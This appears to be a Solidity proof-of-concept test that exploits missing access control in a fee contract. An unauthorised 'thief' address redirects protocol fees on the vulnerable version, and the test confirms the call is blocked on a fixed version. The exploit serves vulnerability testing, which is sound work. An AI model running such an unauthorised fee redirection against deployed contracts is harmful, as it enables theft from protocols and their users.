// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {BzFeeConfig} from "../src/BzFeeConfig.sol";
import {BzFeeConfigFixed} from "../src/BzFeeConfigFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface I { function setFee(uint256) external; function setFeeTo(address) external; function feeTo() external view returns (address); function feeBps() external view returns (uint256); }
contract Blitz_V03_Test {
    address thief = address(0xBAD);
    function _d(bool f) internal returns (I c) { c = f ? I(address(new BzFeeConfigFixed())) : I(address(new BzFeeConfig())); }
    function ex(I c) external { vm.prank(thief); c.setFeeTo(thief); }
    function test_exploitWorksOnVulnerable() public { I c = _d(false); this.ex(c); require(c.feeTo() == thief, "fees redirected"); }
    function test_exploitFailsOnFixed() public { I c = _d(true); bool ok; try this.ex(c) { ok = true; } catch {} require(!ok && c.feeTo() == address(this), "safe"); }
    function _n(I c) internal { c.setFee(100); c.setFeeTo(address(0xFEE)); require(c.feeBps() == 100 && c.feeTo() == address(0xFEE), "owner can"); }
    function test_normalUseVulnerable() public { _n(_d(false)); }
    function test_normalUseFixed() public { _n(_d(true)); }
}
